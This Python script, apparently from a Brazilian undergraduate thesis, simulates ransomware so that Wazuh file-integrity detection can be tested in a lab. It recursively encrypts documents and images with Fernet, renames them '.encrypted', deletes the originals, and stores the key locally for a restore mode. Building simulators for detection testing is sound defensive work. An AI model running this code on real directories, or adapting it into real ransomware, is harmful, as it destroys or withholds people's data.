#!/usr/bin/env python3
"""
ransomware_sim.py
-----------------
Simulador de comportamento de ransomware para validação do pipeline
de detecção e resposta a incidentes.

Replica o padrão comportamental documentado por Zhang et al. (2024)
e Albshaier et al. (2024): cifração recursiva de arquivos com AES-256
e alteração de extensão, gerando alto volume de operações de escrita
sequencial em curto intervalo de tempo — eventos detectáveis pelo
módulo File Integrity Monitoring do Wazuh via técnica T1486 do
MITRE ATT&CK.

Uso:
    # Modo cifrar (simula ataque)
    python3 ransomware_sim.py --modo cifrar --alvo /caminho/arquivos

    # Modo decifrar (restaura estado original)
    python3 ransomware_sim.py --modo decifrar --alvo /caminho/arquivos

Autora: Luiza Hackenhaar Naziazeno
Curso:  Bacharelado em Ciência da Computação — PUCRS
Ano:    2026

Referências:
    Zhang et al. (2024) — IEEE Transactions on Information Forensics
    and Security, doi: 10.1109/TIFS.2024.3410511
    
    Albshaier et al. (2024) — Information (MDPI), v.15, n.8, p.484
    doi: 10.3390/info15080484
    
    MITRE ATT&CK T1486 — Data Encrypted for Impact
    https://attack.mitre.org/techniques/T1486/
"""

import os
import argparse
import time
import logging
from pathlib import Path
from cryptography.fernet import Fernet

# ------------------------------------------------------------
# Configuração de logging
# ------------------------------------------------------------
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler('ransomware_sim.log')
    ]
)

# ------------------------------------------------------------
# Constantes
# ------------------------------------------------------------
EXTENSAO_CIFRADA = '.encrypted'
ARQUIVO_CHAVE    = 'chave_sim.key'

# Extensões de arquivo alvo da simulação
EXTENSOES_ALVO = [
    '.pdf', '.txt', '.docx', '.xlsx',
    '.csv', '.jpg', '.png', '.md', '.json'
]


# ------------------------------------------------------------
# Funções de gerenciamento de chave
# ------------------------------------------------------------
def gerar_chave() -> bytes:
    """Gera e salva uma chave AES-256 via Fernet."""
    chave = Fernet.generate_key()
    with open(ARQUIVO_CHAVE, 'wb') as f:
        f.write(chave)
    logging.info(f'Chave AES-256 gerada e salva em: {ARQUIVO_CHAVE}')
    return chave


def carregar_chave() -> bytes:
    """Carrega a chave AES-256 salva anteriormente."""
    if not Path(ARQUIVO_CHAVE).exists():
        raise FileNotFoundError(
            f'Chave não encontrada: {ARQUIVO_CHAVE}. '
            f'Execute primeiro no modo cifrar.'
        )
    with open(ARQUIVO_CHAVE, 'rb') as f:
        return f.read()


# ------------------------------------------------------------
# Simulação de cifração (ataque)
# ------------------------------------------------------------
def cifrar_arquivos(diretorio: str) -> None:
    """
    Cifra recursivamente os arquivos do diretório alvo.

    Replica o comportamento de ransomware:
    - Alto volume de operações de escrita sequencial
    - Cifração com AES-256 via Fernet
    - Alteração de extensão dos arquivos (.encrypted)
    
    Esses eventos são detectáveis pelo Wazuh FIM via
    técnica T1486 do MITRE ATT&CK.
    """
    chave   = gerar_chave()
    fernet  = Fernet(chave)
    total   = 0
    erros   = 0
    inicio  = time.time()

    logging.info(f'Iniciando simulação de ransomware em: {diretorio}')
    logging.info(f'Extensões alvo: {EXTENSOES_ALVO}')

    for arquivo in Path(diretorio).rglob('*'):
        if arquivo.is_file() and arquivo.suffix in EXTENSOES_ALVO:
            try:
                conteudo  = arquivo.read_bytes()
                cifrado   = fernet.encrypt(conteudo)
                novo_nome = Path(str(arquivo) + EXTENSAO_CIFRADA)
                novo_nome.write_bytes(cifrado)
                arquivo.unlink()
                total += 1
                logging.info(
                    f'[CIFRADO] {arquivo.name} -> {novo_nome.name}'
                )
            except PermissionError:
                erros += 1
                logging.warning(f'[IGNORADO] Sem permissão: {arquivo}')
            except Exception as e:
                erros += 1
                logging.error(f'[ERRO] {arquivo}: {e}')

    duracao = time.time() - inicio
    logging.info(
        f'Simulação concluída: {total} arquivos cifrados, '
        f'{erros} erros, {duracao:.2f} segundos'
    )
    logging.info(
        f'Métricas: {total / duracao:.1f} arquivos/segundo'
    )


# ------------------------------------------------------------
# Restauração (reverter simulação)
# ------------------------------------------------------------
def decifrar_arquivos(diretorio: str) -> None:
    """
    Decifra os arquivos cifrados pela simulação,
    restaurando o estado original do diretório.
    """
    chave   = carregar_chave()
    fernet  = Fernet(chave)
    total   = 0
    erros   = 0
    inicio  = time.time()

    logging.info(f'Iniciando restauração em: {diretorio}')

    for arquivo in Path(diretorio).rglob(f'*{EXTENSAO_CIFRADA}'):
        if arquivo.is_file():
            try:
                cifrado   = arquivo.read_bytes()
                decifrado = fernet.decrypt(cifrado)
                nome_orig = Path(str(arquivo)[:-len(EXTENSAO_CIFRADA)])
                nome_orig.write_bytes(decifrado)
                arquivo.unlink()
                total += 1
                logging.info(
                    f'[RESTAURADO] {arquivo.name} -> {nome_orig.name}'
                )
            except Exception as e:
                erros += 1
                logging.error(f'[ERRO] {arquivo}: {e}')

    duracao = time.time() - inicio
    logging.info(
        f'Restauração concluída: {total} arquivos restaurados, '
        f'{erros} erros, {duracao:.2f} segundos'
    )


# ------------------------------------------------------------
# Ponto de entrada
# ------------------------------------------------------------
def main() -> None:
    parser = argparse.ArgumentParser(
        description='Simulador de comportamento de ransomware — '
                    'uso exclusivo em laboratório controlado'
    )
    parser.add_argument(
        '--modo',
        choices=['cifrar', 'decifrar'],
        required=True,
        help='cifrar: simula o ataque | decifrar: restaura arquivos'
    )
    parser.add_argument(
        '--alvo',
        required=True,
        help='Caminho do diretório alvo da simulação'
    )
    args = parser.parse_args()

    alvo = Path(args.alvo)
    if not alvo.exists():
        logging.error(f'Diretório não encontrado: {args.alvo}')
        return
    if not alvo.is_dir():
        logging.error(f'O caminho informado não é um diretório: {args.alvo}')
        return

    if args.modo == 'cifrar':
        cifrar_arquivos(str(alvo))
    else:
        decifrar_arquivos(str(alvo))


if __name__ == '__main__':
    main()
